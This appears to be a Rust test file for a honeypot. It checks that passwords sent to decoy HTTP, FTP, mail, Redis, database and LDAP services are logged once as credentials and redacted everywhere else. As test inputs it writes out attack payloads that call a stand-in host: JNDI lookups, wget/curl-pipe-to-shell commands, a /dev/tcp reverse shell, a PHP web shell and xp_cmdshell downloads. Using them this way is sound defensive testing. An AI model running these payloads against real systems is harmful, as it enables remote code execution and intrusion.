//! Where passwords end up, over every event of a session: services × ways to send a password ×
//! payloads that look like one.
//!
//! The rule, checked in both directions:
//!
//! * a password is in exactly one credential event, and in no other event: not as text, not
//!   in hexadecimal, not in the form it was sent in (base64);
//! * what is not a password can be read in some event: exploit payloads, shell commands, lines
//!   cut short, values that are not the base64 they claim to be, very long values.

use crate::common::*;
#[cfg(any(feature = "svc-redis", feature = "svc-postgres", feature = "svc-mysql"))]
use rsh_farm::NodeConfig;

use base64::Engine as _;
use base64::engine::general_purpose::STANDARD;
use serde_json::Value;

/// One thing sent on a connection of its own.
struct Sent {
    case: &'static str,
    /// The password it carries, if any, and the other forms it travels in.
    secret: Option<(&'static str, Vec<String>)>,
    /// Texts it carries that are no password.
    evidence: Vec<String>,
    /// The password is also part of other words, which stay.
    in_words: bool,
}

fn secret(case: &'static str, password: &'static str) -> Sent {
    Sent {
        case,
        secret: Some((password, Vec::new())),
        evidence: Vec::new(),
        in_words: false,
    }
}

fn evidence(case: &'static str, texts: &[&str]) -> Sent {
    Sent {
        case,
        secret: None,
        evidence: texts.iter().map(|t| (*t).to_owned()).collect(),
        in_words: false,
    }
}

/// A password that other words of the session hold: it is reported once, and the words stay.
#[cfg(feature = "svc-postgres")]
fn secret_in_words(case: &'static str, password: &'static str) -> Sent {
    Sent {
        in_words: true,
        ..secret(case, password)
    }
}

impl Sent {
    fn also_as(mut self, form: impl Into<String>) -> Self {
        if let Some((_, forms)) = &mut self.secret {
            forms.push(form.into());
        }
        self
    }

    fn keeping(mut self, text: &str) -> Self {
        self.evidence.push(text.to_owned());
        self
    }
}

fn b64(text: &str) -> String {
    STANDARD.encode(text)
}

/// Every string of an event, names included.
fn strings<'a>(v: &'a Value, out: &mut Vec<&'a str>) {
    match v {
        Value::String(s) => out.push(s),
        Value::Array(a) => a.iter().for_each(|x| strings(x, out)),
        Value::Object(o) => o.iter().for_each(|(k, x)| {
            out.push(k);
            strings(x, out);
        }),
        _ => {}
    }
}

/// The byte strings of an event that are written as arrays of numbers.
fn byte_arrays(v: &Value, out: &mut Vec<String>) {
    match v {
        Value::Array(a) => {
            let bytes: Option<Vec<u8>> = a
                .iter()
                .map(|x| x.as_u64().and_then(|n| u8::try_from(n).ok()))
                .collect();
            match bytes {
                Some(b) if !b.is_empty() => out.push(String::from_utf8_lossy(&b).into_owned()),
                _ => a.iter().for_each(|x| byte_arrays(x, out)),
            }
        }
        Value::Object(o) => o.values().for_each(|x| byte_arrays(x, out)),
        _ => {}
    }
}

/// Whether `event` shows `text`, as it is, in hexadecimal or as a byte array.
fn shows(event: &Value, text: &str) -> bool {
    let mut bytes = Vec::new();
    byte_arrays(event, &mut bytes);
    if bytes.iter().any(|b| b.contains(text)) {
        return true;
    }
    let mut all = Vec::new();
    strings(event, &mut all);
    let hex = hex::encode(text);
    all.iter().any(|s| s.contains(text) || s.contains(&hex))
}

/// The rule over the events of the sessions that were sent `table`.
fn check(service: &str, events: &[Value], table: &[Sent]) {
    let mut wrong = Vec::new();
    let (credentials, others): (Vec<&Value>, Vec<&Value>) = events
        .iter()
        .partition(|e| dataset(e) == "rshoney.credential");
    for sent in table {
        let case = sent.case;
        if let Some((password, forms)) = &sent.secret {
            let reporting = credentials.iter().filter(|e| shows(e, password)).count();
            if reporting != 1 {
                wrong.push(format!(
                    "{case}: {password} is in {reporting} credential events"
                ));
            }
            for e in others.iter().filter(|_| !sent.in_words) {
                if let Some(form) = std::iter::once(*password)
                    .chain(forms.iter().map(String::as_str))
                    .find(|form| shows(e, form))
                {
                    wrong.push(format!("{case}: {form} is in {e}"));
                }
            }
        }
        for text in &sent.evidence {
            if !events.iter().any(|e| shows(e, text)) {
                wrong.push(format!("{case}: {text} is in no event"));
            }
        }
    }
    assert!(
        wrong.is_empty(),
        "{service}:\n{}\n\nevents:\n{}",
        wrong.join("\n"),
        events
            .iter()
            .map(Value::to_string)
            .collect::<Vec<_>>()
            .join("\n")
    );
}

// ---------------------------------------------------------------------------------------------
// HTTP
// ---------------------------------------------------------------------------------------------

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn http_passwords_are_in_credential_events_and_payloads_stay_readable() {
    let mut farm = Farm::start(FarmOpts::default()).await;
    let addr = farm.http_addr();
    let basic = |user_password: &str| b64(user_password);
    let long = "A".repeat(900);
    let jndi = "${jndi:ldap://198.51.100.9:1389/Exploit}";
    let shell = "() { :;}; /bin/bash -c 'wget http://198.51.100.9/s.sh|sh'";
    // (request line, a header, what is sent)
    let table: Vec<(&str, String, Sent)> = vec![
        (
            "GET /a HTTP/1.1",
            format!("Authorization: Basic {}", basic("alice:Tbl-Basic-1")),
            secret("basic", "Tbl-Basic-1").also_as(basic("alice:Tbl-Basic-1")),
        ),
        (
            "GET /b HTTP/1.1",
            format!("Authorization: Basic\t{}", basic("bob:Tbl-Tab-2")),
            secret("basic after a tab", "Tbl-Tab-2").also_as(basic("bob:Tbl-Tab-2")),
        ),
        (
            "GET http://u:Tbl-Url-3@198.51.100.9/proxied HTTP/1.1",
            "Accept: */*".into(),
            secret("password of a target URL", "Tbl-Url-3").keeping("198.51.100.9/proxied"),
        ),
        (
            "GET /c HTTP/1.1",
            "Referer: http://u:Tbl-Ref-4@198.51.100.9/from".into(),
            secret("password of a Referer URL", "Tbl-Ref-4").keeping("198.51.100.9/from"),
        ),
        (
            "GET /d HTTP/1.1",
            format!("User-Agent: {jndi}"),
            evidence("jndi in User-Agent", &[jndi]),
        ),
        (
            "GET /e HTTP/1.1",
            format!("Authorization: Basic {jndi}"),
            evidence("jndi as Basic", &[jndi]),
        ),
        (
            "GET /f HTTP/1.1",
            "Authorization: Basic admin:not-base64".into(),
            evidence("Basic that is not base64", &["admin:not-base64"]),
        ),
        (
            "GET /g HTTP/1.1",
            format!("X-Api-Version: {shell}"),
            evidence("shell command", &[shell]),
        ),
        (
            "GET /h HTTP/1.1",
            format!("Authorization: Basic {long}!"),
            evidence("very long Basic", &[&long]),
        ),
        (
            "GET /i HTTP/1.1",
            "Referer: http://u:${env:AWS_SECRET}@198.51.100.9/".into(),
            evidence(
                "lookup in the place of a URL password",
                &["${env:AWS_SECRET}"],
            ),
        ),
        (
            "GET /j HTTP/1.1",
            format!("Authorization: Bearer {jndi}"),
            evidence("jndi as a token", &[jndi]),
        ),
    ];
    for (line, header, _) in &table {
        let request =
            format!("{line}\r\nHost: shop.example\r\n{header}\r\nConnection: close\r\n\r\n");
        let _ = http_once(addr, request.as_bytes()).await;
    }
    let events = farm.wait_summaries(table.len()).await;
    farm.stop().await;
    let table: Vec<Sent> = table.into_iter().map(|(_, _, sent)| sent).collect();
    check("http", &events, &table);
}

// ---------------------------------------------------------------------------------------------
// FTP
// ---------------------------------------------------------------------------------------------

#[cfg(feature = "svc-ftp")]
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn ftp_passwords_are_in_credential_events_and_payloads_stay_readable() {
    use crate::svc_ftp_support::{FTP, Ftp, Variant, ftp_farm};

    let mut farm = ftp_farm(Variant::Kestrel).await;
    let addr = farm.addr(DECOY_IP, FTP);
    // (bytes sent after the greeting, what is sent)
    let table: Vec<(&[u8], Sent)> = vec![
        (
            b"USER mallory\r\nPASS Tbl-Ftp-1\r\nQUIT\r\n",
            secret("PASS", "Tbl-Ftp-1"),
        ),
        (
            b"USER mallory\r\n PASS Tbl-Ftp-2\r\nQUIT\r\n",
            secret("PASS after a space", "Tbl-Ftp-2"),
        ),
        (
            b"USER mallory\r\nPASS Tbl-Ftp-3\nQUIT\r\n",
            secret("PASS ended by a bare line feed", "Tbl-Ftp-3"),
        ),
        (
            b"USER ${jndi:ldap://198.51.100.9/u}\r\nQUIT\r\n",
            evidence("jndi as a user", &["${jndi:ldap://198.51.100.9/u}"]),
        ),
        (
            b"SITE EXEC ;wget http://198.51.100.9/x.sh|sh\r\nQUIT\r\n",
            evidence("shell command", &[";wget http://198.51.100.9/x.sh|sh"]),
        ),
        (
            b"USER mallory\r\nPASS Tbl-Cut-Line",
            evidence("password line cut short", &["Tbl-Cut-Line"]),
        ),
    ];
    for (bytes, _) in &table {
        let mut c = Ftp::tcp(addr).await;
        let _ = c.reply().await;
        let _ = c.send_raw(bytes).await;
        // Replies are read until the server closes, or has nothing left to say.
        while let Ok(Some(_)) =
            tokio::time::timeout(std::time::Duration::from_millis(400), c.try_reply()).await
        {
        }
    }
    let events = farm.wait_summaries(table.len()).await;
    farm.stop().await;
    let table: Vec<Sent> = table.into_iter().map(|(_, sent)| sent).collect();
    check("ftp", &events, &table);
}

// ---------------------------------------------------------------------------------------------
// Mail
// ---------------------------------------------------------------------------------------------

/// Sends `bytes` after the greeting of a mail service over TLS and reads until it is silent.
#[cfg(feature = "svc-mail")]
async fn mail_session(addr: std::net::SocketAddr, tls: bool, bytes: &[u8]) {
    use crate::svc_mail_support::Conn;

    let mut c = if tls {
        Conn::tls(addr).await
    } else {
        Conn::tcp(addr).await
    };
    let _ = c.line().await;
    let _ = c.send_raw(bytes).await;
    while let Ok(Some(_)) =
        tokio::time::timeout(std::time::Duration::from_millis(400), c.line()).await
    {}
}

#[cfg(feature = "svc-mail")]
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn mail_passwords_are_in_credential_events_and_payloads_stay_readable() {
    use crate::svc_mail_support::{IMAPS, POP3S, SMTP, SMTPS, mail_farm};

    let mut farm = mail_farm().await;
    let plain = |password: &str| b64(&format!("\0mallory\0{password}"));
    let jndi = "${jndi:ldap://198.51.100.9/m}";
    // (port, bytes sent after the greeting, what is sent)
    let table: Vec<(u16, String, Sent)> = vec![
        (
            SMTPS,
            format!(
                "EHLO h.example\r\nAUTH PLAIN {}\r\nQUIT\r\n",
                plain("Tbl-Smtp-1")
            ),
            secret("SMTP AUTH PLAIN", "Tbl-Smtp-1").also_as(plain("Tbl-Smtp-1")),
        ),
        (
            SMTPS,
            format!(
                "EHLO h.example\r\nAUTH LOGIN\r\n{}\r\n{}\r\nQUIT\r\n",
                b64("mallory"),
                b64("Tbl-Smtp-2")
            ),
            secret("SMTP AUTH LOGIN", "Tbl-Smtp-2").also_as(b64("Tbl-Smtp-2")),
        ),
        (
            SMTPS,
            format!(
                "EHLO h.example\r\nAUTH LOGIN\r\n{}\r\n{}",
                b64("mallory"),
                b64("Tbl-Smtp-3")
            ),
            // A line never finished is reported as the bytes sent: base64 of `Tbl-Smtp-3`.
            secret("SMTP password line cut short", "VGJsLVNtdHAtMw==").also_as("Tbl-Smtp-3"),
        ),
        (
            SMTP,
            format!(
                "EHLO h.example\r\nAUTH LOGIN\r\n{}\r\n{}\r\nQUIT\r\n",
                b64("mallory"),
                b64("Tbl-Smtp-4")
            ),
            secret("SMTP AUTH LOGIN continued after a refusal", "Tbl-Smtp-4")
                .also_as(b64("Tbl-Smtp-4")),
        ),
        (
            SMTP,
            format!(
                "EHLO h.example\r\nAUTH PLAIN {}\r\nQUIT\r\n",
                plain("Tbl-Smtp-5")
            ),
            secret("SMTP AUTH PLAIN without TLS", "Tbl-Smtp-5").also_as(plain("Tbl-Smtp-5")),
        ),
        (
            SMTPS,
            format!("EHLO h.example\r\nMAIL FROM:<{jndi}@example.test>\r\nQUIT\r\n"),
            evidence("jndi as a sender", &[jndi]),
        ),
        (
            SMTPS,
            "EHLO h.example\r\nVRFY ;cat /etc/passwd\r\nQUIT\r\n".into(),
            evidence("shell command", &[";cat /etc/passwd"]),
        ),
        (
            IMAPS,
            "a1 LOGIN mallory Tbl-Imap-1\r\na2 LOGOUT\r\n".into(),
            secret("IMAP LOGIN", "Tbl-Imap-1"),
        ),
        (
            IMAPS,
            "a1 LOGIN mallory \"Tbl-Imap-2\"\r\na2 LOGOUT\r\n".into(),
            secret("IMAP LOGIN quoted", "Tbl-Imap-2"),
        ),
        (
            IMAPS,
            format!(
                "a1 AUTHENTICATE PLAIN {}\r\na2 LOGOUT\r\n",
                plain("Tbl-Imap-3")
            ),
            secret("IMAP AUTHENTICATE PLAIN", "Tbl-Imap-3").also_as(plain("Tbl-Imap-3")),
        ),
        (
            IMAPS,
            "a1 LOGIN mallory Tbl-Imap-4\na2 LOGOUT\r\n".into(),
            secret("IMAP LOGIN ended by a bare line feed", "Tbl-Imap-4"),
        ),
        (
            IMAPS,
            format!("a1 SELECT {jndi}\r\na2 LOGOUT\r\n"),
            evidence("jndi as a mailbox", &[jndi]),
        ),
        (
            IMAPS,
            "a1 LOGIN mallory Tbl-Cut-Imap".into(),
            evidence("password line cut short", &["Tbl-Cut-Imap"]),
        ),
        (
            POP3S,
            "USER mallory\r\nPASS Tbl-Pop-1\r\nQUIT\r\n".into(),
            secret("POP3 PASS", "Tbl-Pop-1"),
        ),
        (
            POP3S,
            "USER mallory\r\nPASS Tbl-Pop-2\nQUIT\r\n".into(),
            secret("POP3 PASS ended by a bare line feed", "Tbl-Pop-2"),
        ),
    ];
    for (port, bytes, _) in &table {
        mail_session(farm.addr(DECOY_IP, *port), *port != SMTP, bytes.as_bytes()).await;
    }
    let events = farm.wait_summaries(table.len()).await;
    farm.stop().await;
    let table: Vec<Sent> = table.into_iter().map(|(_, _, sent)| sent).collect();
    check("mail", &events, &table);
}

// ---------------------------------------------------------------------------------------------
// Redis
// ---------------------------------------------------------------------------------------------

#[cfg(feature = "svc-redis")]
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn redis_passwords_are_in_credential_events_and_payloads_stay_readable() {
    use crate::svc_redis_support::{ALPHA_SERVICE, HONEY, REDIS_PORT, Resp, redis_farm};

    let mut farm = redis_farm(ALPHA_SERVICE).await;
    let addr = farm.addr(DECOY_IP, REDIS_PORT);
    let lua = "return redis.call('AUTH','Tbl-Redis-4')";
    let jndi = "${jndi:ldap://198.51.100.9/r}";
    let shell = "os.execute('curl http://198.51.100.9/r.sh|sh')";
    let table: Vec<(Vec<&str>, Sent)> = vec![
        (vec!["AUTH", "Tbl-Redis-1"], secret("AUTH", "Tbl-Redis-1")),
        (
            vec!["ACL", "SETUSER", "eve", "on", ">Tbl-Redis-2"],
            secret("ACL SETUSER", "Tbl-Redis-2"),
        ),
        (
            vec!["CONFIG", "SET", "requirepass", "Tbl-Redis-3"],
            secret("CONFIG SET requirepass", "Tbl-Redis-3"),
        ),
        (
            vec!["EVAL", lua, "0"],
            secret("AUTH in a script", "Tbl-Redis-4"),
        ),
        (vec!["SET", "k", jndi], evidence("jndi as a value", &[jndi])),
        (
            vec!["EVAL", shell, "0"],
            evidence("shell command in a script", &[shell]),
        ),
    ];
    for (command, _) in &table {
        let s = tokio::net::TcpStream::connect(addr)
            .await
            .unwrap_or_else(|e| panic!("{e}"));
        let mut c = Resp::new(s);
        if command.first() != Some(&"AUTH") {
            let _ = c.cmd(&["AUTH", HONEY.0, HONEY.1]).await;
        }
        let _ = c.cmd(command).await;
    }
    let events = farm.wait_summaries(table.len()).await;
    farm.stop().await;
    let table: Vec<Sent> = table.into_iter().map(|(_, sent)| sent).collect();
    check("redis", &events, &table);
}

// ---------------------------------------------------------------------------------------------
// PostgreSQL
// ---------------------------------------------------------------------------------------------

#[cfg(feature = "svc-postgres")]
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn postgres_passwords_are_in_credential_events_and_payloads_stay_readable() {
    use crate::svc_postgres_support::{DBADMIN, PG, Variant, pg_farm, tls_login};

    let mut farm = pg_farm(Variant::A).await;
    let addr = farm.addr(DECOY_IP, PG);
    // (the queries of one session, what is sent)
    let table: Vec<(Vec<&str>, Sent)> = vec![
        (
            vec!["CREATE ROLE eve LOGIN PASSWORD 'Tbl-Pg-1'"],
            secret("CREATE ROLE", "Tbl-Pg-1"),
        ),
        (
            vec!["COPY t TO PROGRAM 'curl http://u:Tbl-Pg-2@198.51.100.9/pg.sh|sh'"],
            secret("URL in COPY PROGRAM", "Tbl-Pg-2").keeping("198.51.100.9/pg.sh|sh"),
        ),
        (
            vec![
                "SELECT * FROM dblink('host=198.51.100.9 password=Tbl-Pg-3 host=h2 password=Tbl-Pg-4', 'select 1') AS t(x int)",
            ],
            secret("dblink connection string", "Tbl-Pg-3").keeping("host=198.51.100.9"),
        ),
        (
            vec![
                "CREATE ROLE eve LOGIN PASSWORD 'cmdshell'",
                "COPY t TO PROGRAM 'xp_cmdshell whoami'",
            ],
            secret_in_words("password that is part of another word", "cmdshell")
                .keeping("xp_cmdshell whoami"),
        ),
        (
            vec!["SELECT '${jndi:ldap://198.51.100.9/p}'"],
            evidence("jndi in a literal", &["${jndi:ldap://198.51.100.9/p}"]),
        ),
        (
            vec!["COPY t TO PROGRAM 'bash -i >& /dev/tcp/198.51.100.9/4444 0>&1'"],
            evidence(
                "reverse shell",
                &["bash -i >& /dev/tcp/198.51.100.9/4444 0>&1"],
            ),
        ),
    ];
    for (queries, _) in &table {
        let (mut c, login) = tls_login(addr, DBADMIN.0, DBADMIN.1, "appdb").await;
        assert!(login.ok, "{login:?}");
        for sql in queries {
            let _ = c.query(sql).await;
        }
        c.terminate().await;
    }
    let events = farm.wait_summaries(table.len()).await;
    farm.stop().await;
    let mut table: Vec<Sent> = table.into_iter().map(|(_, sent)| sent).collect();
    // The second password of the connection string above.
    table.push(secret("second password of one literal", "Tbl-Pg-4"));
    check("postgres", &events, &table);
}

// ---------------------------------------------------------------------------------------------
// MySQL
// ---------------------------------------------------------------------------------------------

#[cfg(feature = "svc-mysql")]
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn mysql_passwords_are_in_credential_events_and_payloads_stay_readable() {
    use crate::svc_mysql_support::{APPUSER, MY, MyConn, Variant, my_farm};

    let mut farm = my_farm(Variant::A).await;
    let addr = farm.addr(DECOY_IP, MY);
    let shell = "<?php system($_GET[c]); ?>";
    let webshell = format!("SELECT '{shell}' INTO OUTFILE '/var/www/html/s.php'");
    let table: Vec<(&str, Sent)> = vec![
        (
            "CREATE USER eve@'%' IDENTIFIED BY 'Tbl-My-1'",
            secret("CREATE USER", "Tbl-My-1"),
        ),
        (
            "INSERT INTO users (user, password) VALUES ('eve', 'Tbl-My-2')",
            secret("INSERT into a password column", "Tbl-My-2"),
        ),
        (
            "CREATE SERVER f FOREIGN DATA WRAPPER mysql OPTIONS (HOST '198.51.100.9', PASSWORD 'Tbl-My-3')",
            secret("FEDERATED server", "Tbl-My-3").keeping("198.51.100.9"),
        ),
        (webshell.as_str(), evidence("web shell", &[shell])),
        (
            "SELECT '${jndi:ldap://198.51.100.9/y}'",
            evidence("jndi in a literal", &["${jndi:ldap://198.51.100.9/y}"]),
        ),
    ];
    for (sql, _) in &table {
        let mut c = MyConn::connect(addr).await;
        let login = c.login(APPUSER.0, APPUSER.1, Some("app")).await;
        assert!(login.ok, "{login:?}");
        let _ = c.query(sql).await;
        c.quit().await;
    }
    let events = farm.wait_summaries(table.len()).await;
    farm.stop().await;
    let table: Vec<Sent> = table.into_iter().map(|(_, sent)| sent).collect();
    check("mysql", &events, &table);
}

// ---------------------------------------------------------------------------------------------
// SQL Server
// ---------------------------------------------------------------------------------------------

#[cfg(feature = "svc-tds")]
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn tds_passwords_are_in_credential_events_and_payloads_stay_readable() {
    use crate::svc_tds_support::{ALPHA_SERVICE, Client, SA, TDS_PORT, logged, nvarchar, tds_farm};

    let mut farm = tds_farm(ALPHA_SERVICE).await;
    let addr = farm.addr(DECOY_IP, TDS_PORT);
    let shell = "powershell -enc SQBFAFgA";
    let encoded = format!("EXEC xp_cmdshell '{shell}'");
    let many: String = (1..=20)
        .map(|n| format!("CREATE LOGIN m{n} WITH PASSWORD = 'Tbl-Many-{n:02}';\n"))
        .collect();
    // (a batch, or a procedure with its string parameters; what is sent)
    type Request<'a> = Result<&'a str, (&'a str, Vec<(&'a str, &'a str)>)>;
    let table: Vec<(Request<'_>, Sent)> = vec![
        (
            Ok("CREATE LOGIN eve WITH PASSWORD = 'Tbl-Tds-1'"),
            secret("CREATE LOGIN", "Tbl-Tds-1"),
        ),
        (
            Err((
                "sp_executesql",
                vec![
                    ("", "CREATE LOGIN f WITH PASSWORD = @p"),
                    ("", "@p nvarchar(20)"),
                    ("@p", "Tbl-Tds-2"),
                ],
            )),
            secret("sp_executesql parameter", "Tbl-Tds-2"),
        ),
        (
            Ok(
                "EXEC sp_executesql N'CREATE LOGIN g WITH PASSWORD = @p', N'@p nvarchar(20)', @p = 'Tbl-Tds-3'",
            ),
            secret("sp_executesql in a batch", "Tbl-Tds-3"),
        ),
        (
            Ok(
                "EXEC xp_cmdshell 'certutil -urlcache -f http://u:Tbl-Tds-4@198.51.100.9/Zx15.exe x.exe'",
            ),
            secret("URL in xp_cmdshell", "Tbl-Tds-4").keeping("198.51.100.9/Zx15.exe"),
        ),
        (Ok(encoded.as_str()), evidence("encoded command", &[shell])),
        // More passwords than a request reports: the rest are not cut.
        (
            Ok(many.as_str()),
            secret("first of many logins", "Tbl-Many-01").keeping("Tbl-Many-20"),
        ),
    ];
    for (request, _) in &table {
        let s = tokio::net::TcpStream::connect(addr)
            .await
            .unwrap_or_else(|e| panic!("{e}"));
        let mut c = Client::new(s);
        assert!(logged(&c.logged_in(SA.0, SA.1).await));
        match request {
            Ok(sql) => {
                let _ = c.batch(sql).await;
            }
            Err((procedure, params)) => {
                let params: Vec<_> = params.iter().map(|(n, v)| nvarchar(n, v)).collect();
                let _ = c.rpc(procedure, &params).await;
            }
        }
    }
    let events = farm.wait_summaries(table.len()).await;
    farm.stop().await;
    let table: Vec<Sent> = table.into_iter().map(|(_, sent)| sent).collect();
    check("tds", &events, &table);
}

/// A password is cut at the argument it was read from. A command, or anything else, with the
/// same text is what the client sent as something else.
#[cfg(feature = "svc-tds")]
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn tds_cuts_the_argument_a_password_was_read_from() {
    use crate::svc_tds_support::{
        ALPHA_SERVICE, Client, SA, TDS_PORT, db_commands, logged, nvarchar, str_at, tds_farm,
    };

    let mut farm = tds_farm(ALPHA_SERVICE).await;
    let addr = farm.addr(DECOY_IP, TDS_PORT);
    let run = "CREATE LOGIN f WITH PASSWORD = @p; EXEC xp_cmdshell @c";
    // (what the call passes, which of its arguments is the password)
    let calls: Vec<(Vec<(&str, &str)>, usize)> = vec![
        // By name.
        (
            vec![
                ("", run),
                ("", "@p nvarchar(20), @c nvarchar(20)"),
                ("@p", "whoami"),
                ("@c", "whoami"),
            ],
            2,
        ),
        // By the place in the declaration.
        (
            vec![
                ("", run),
                ("", "@c nvarchar(20), @p nvarchar(20)"),
                ("", "whoami"),
                ("", "whoami"),
            ],
            3,
        ),
    ];
    for (params, _) in &calls {
        let s = tokio::net::TcpStream::connect(addr)
            .await
            .unwrap_or_else(|e| panic!("{e}"));
        let mut c = Client::new(s);
        assert!(logged(&c.logged_in(SA.0, SA.1).await));
        let params: Vec<_> = params.iter().map(|(n, v)| nvarchar(n, v)).collect();
        let _ = c.rpc("sp_executesql", &params).await;
    }
    let events = farm.wait_summaries(calls.len()).await;
    farm.stop().await;
    let rpcs = db_commands(&events, "RPC");
    assert_eq!(rpcs.len(), calls.len(), "{rpcs:?}");
    let mut passwords: Vec<usize> = Vec::new();
    for rpc in &rpcs {
        let value = |i: usize| str_at(rpc, &format!("/rshoney/db/calls/0/params/{i}/value"));
        let (password, command) = match (value(2), value(3)) {
            (Some("whoami"), _) => (3, 2),
            _ => (2, 3),
        };
        assert_eq!(value(password), Some("[redacted]"), "{rpc}");
        assert_eq!(value(command), Some("whoami"), "{rpc}");
        passwords.push(password);
    }
    passwords.sort_unstable();
    assert_eq!(passwords, calls.iter().map(|c| c.1).collect::<Vec<_>>());
}

// ---------------------------------------------------------------------------------------------
// LDAP (the engine hides the passwords itself; checked here)
// ---------------------------------------------------------------------------------------------

#[cfg(feature = "svc-directory")]
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn ldap_passwords_are_in_credential_events_and_payloads_stay_readable() {
    use crate::svc_directory_support::{ALICE, BASE_DN, DirFarm, DirOpts, LDAP, Ldap};
    use rsh_proto_ldap::filter::Ava;
    use rsh_proto_ldap::msg::{Change, CompareRequest, ModifyRequest, PartialAttribute};
    use rsh_proto_ldap::{Octets, ProtocolOp};

    let mut d = DirFarm::start(DirOpts::ldap()).await;
    let addr = d.tcp(LDAP);
    let me = format!("uid={},ou=people,{BASE_DN}", ALICE.0);
    let jndi = "${jndi:ldap://198.51.100.9:1389/Exploit}";
    let shell = "$(curl http://198.51.100.9/p.sh|sh)";
    let long = "A".repeat(900);

    let mut c = Ldap::tcp(addr).await;
    assert_eq!(c.bind(&me, ALICE.1).await.code, 0);
    c.send(ProtocolOp::CompareRequest(CompareRequest {
        dn: Octets::from(me.as_str()),
        ava: Ava {
            attribute: Octets::from("userPassword"),
            value: Octets::from("Tbl-Ldap-Compare"),
        },
    }))
    .await;
    assert!(c.recv().await.is_some());
    c.search(BASE_DN, 2, "(userPassword=Tbl-Ldap-Filter)", &["cn"])
        .await;
    c.search(BASE_DN, 2, &format!("(cn={jndi})"), &["cn"]).await;
    let change = |operation, name: &str, value: &str| Change {
        operation,
        modification: PartialAttribute {
            name: Octets::from(name),
            values: vec![Octets::from(value)],
        },
    };
    c.send(ProtocolOp::ModifyRequest(ModifyRequest {
        dn: Octets::from(me.as_str()),
        changes: vec![
            change(1, "userPassword", "Tbl-Ldap-Delete"),
            change(0, "userPassword", "Tbl-Ldap-Add"),
            change(2, "description", shell),
        ],
    }))
    .await;
    assert!(c.recv().await.is_some());
    let new = b"Tbl-Ldap-Modify";
    let mut value = vec![0x30, 2 + new.len() as u8, 0x82, new.len() as u8];
    value.extend(new);
    let _ = c.extended("1.3.6.1.4.1.4203.1.11.1", Some(value)).await;
    c.unbind().await;

    let mut c = Ldap::tcp(addr).await;
    let _ = c
        .bind(&format!("uid={jndi},ou=people,{BASE_DN}"), "Tbl-Ldap-Jndi")
        .await;
    let _ = c.bind(&long, "Tbl-Ldap-Long").await;
    // A simple bind whose length is written the long way: tolerated, and reported.
    let password = b"Tbl-Ldap-Raw";
    let mut bind = vec![
        0x02,
        0x01,
        0x03,
        0x04,
        0x01,
        b'x',
        0x80,
        password.len() as u8,
    ];
    bind.extend(password);
    let mut message = vec![0x02, 0x01, 0x09, 0x60, 0x81, bind.len() as u8];
    message.extend(bind);
    let mut frame = vec![0x30, message.len() as u8];
    frame.extend(message);
    c.send_raw(&frame).await;
    let _ = c.recv().await;
    drop(c);

    let events = d.farm.wait_summaries(2).await;
    d.farm.stop().await;
    let table = [
        secret("compare", "Tbl-Ldap-Compare"),
        secret("filter", "Tbl-Ldap-Filter"),
        secret("deleted value", "Tbl-Ldap-Delete"),
        secret("added value", "Tbl-Ldap-Add").keeping(shell),
        secret("password modify", "Tbl-Ldap-Modify"),
        secret("bind with a lookup as the name", "Tbl-Ldap-Jndi").keeping(jndi),
        secret("bind with a very long name", "Tbl-Ldap-Long").keeping(&long),
        secret("bind of an odd encoding", "Tbl-Ldap-Raw"),
        evidence("lookup in a filter", &[jndi]),
    ];
    check("ldap", &events, &table);
}

// ---------------------------------------------------------------------------------------------
// Floods: a queue far too small for what one session sends at once
// ---------------------------------------------------------------------------------------------

/// Gives the gateway's `kind` service a queue of sixteen events.
#[cfg(any(feature = "svc-redis", feature = "svc-postgres", feature = "svc-mysql"))]
fn small_queue(c: &mut NodeConfig, kind: &str, dir: &std::path::Path) {
    let path = c
        .catalog
        .descriptors
        .get_mut(kind)
        .and_then(|d| d.get_mut("illustrative-gateway"))
        .expect("the gateway's descriptor");
    let text = std::fs::read_to_string(&*path).unwrap();
    let text = text.replace("event_queue: 1024", "event_queue: 16");
    assert!(text.contains("event_queue: 16"), "{text}");
    *path = dir.join(format!("small-{kind}.yaml"));
    std::fs::write(&*path, text).unwrap();
}

/// How the passwords of a flood start. [`shows`] looks for it in hexadecimal too, so it is
/// longer than what the random identifiers of a thousand events hold by chance.
#[cfg(any(feature = "svc-redis", feature = "svc-postgres", feature = "svc-mysql"))]
const FLOOD: &str = "Flood-";

/// Every password sent is in one credential event, and no other event shows one.
#[cfg(any(feature = "svc-redis", feature = "svc-postgres", feature = "svc-mysql"))]
fn check_flood(events: &[Value], sent: &[String]) {
    let mut reported = std::collections::HashMap::new();
    for e in events {
        if dataset(e) == "rshoney.credential" {
            let mut all = Vec::new();
            strings(e, &mut all);
            for s in all.into_iter().filter(|s| s.starts_with(FLOOD)) {
                *reported.entry(s).or_insert(0) += 1;
            }
        } else {
            assert!(!shows(e, FLOOD), "{e}");
        }
    }
    let lost = sent
        .iter()
        .filter(|p| reported.get(p.as_str()) != Some(&1))
        .count();
    assert_eq!(lost, 0, "of {}", sent.len());
}

// One thread: the flood is read while nothing empties the queue, unless the engine waits.
#[cfg(feature = "svc-redis")]
#[tokio::test]
async fn redis_flood_loses_no_password() {
    use crate::svc_redis_support::{
        ALPHA_SERVICE, REDIS_PORT, configure_redis, encode, redis_surface,
    };
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let mut farm = Farm::start(FarmOpts {
        configure: Some(Box::new(|c: &mut NodeConfig, dir| {
            configure_redis(c, Some(ALPHA_SERVICE));
            small_queue(c, "redis", dir);
        })),
        decoys_from: Some(Box::new(|f: &Fleet| {
            vec![f.decoy_with(&f.decoy, DECOY_IP, vec![redis_surface()])]
        })),
        ..FarmOpts::default()
    })
    .await;
    let sent: Vec<String> = (0..1000).map(|i| format!("{FLOOD}{i:05}")).collect();
    let mut flood = Vec::new();
    for password in &sent {
        let rule = format!(">{password}");
        flood.extend(encode(&[b"ACL", b"SETUSER", b"eve", rule.as_bytes()]));
    }
    let s = tokio::net::TcpStream::connect(farm.addr(DECOY_IP, REDIS_PORT))
        .await
        .unwrap();
    let (mut r, mut w) = s.into_split();
    let writer = tokio::spawn(async move {
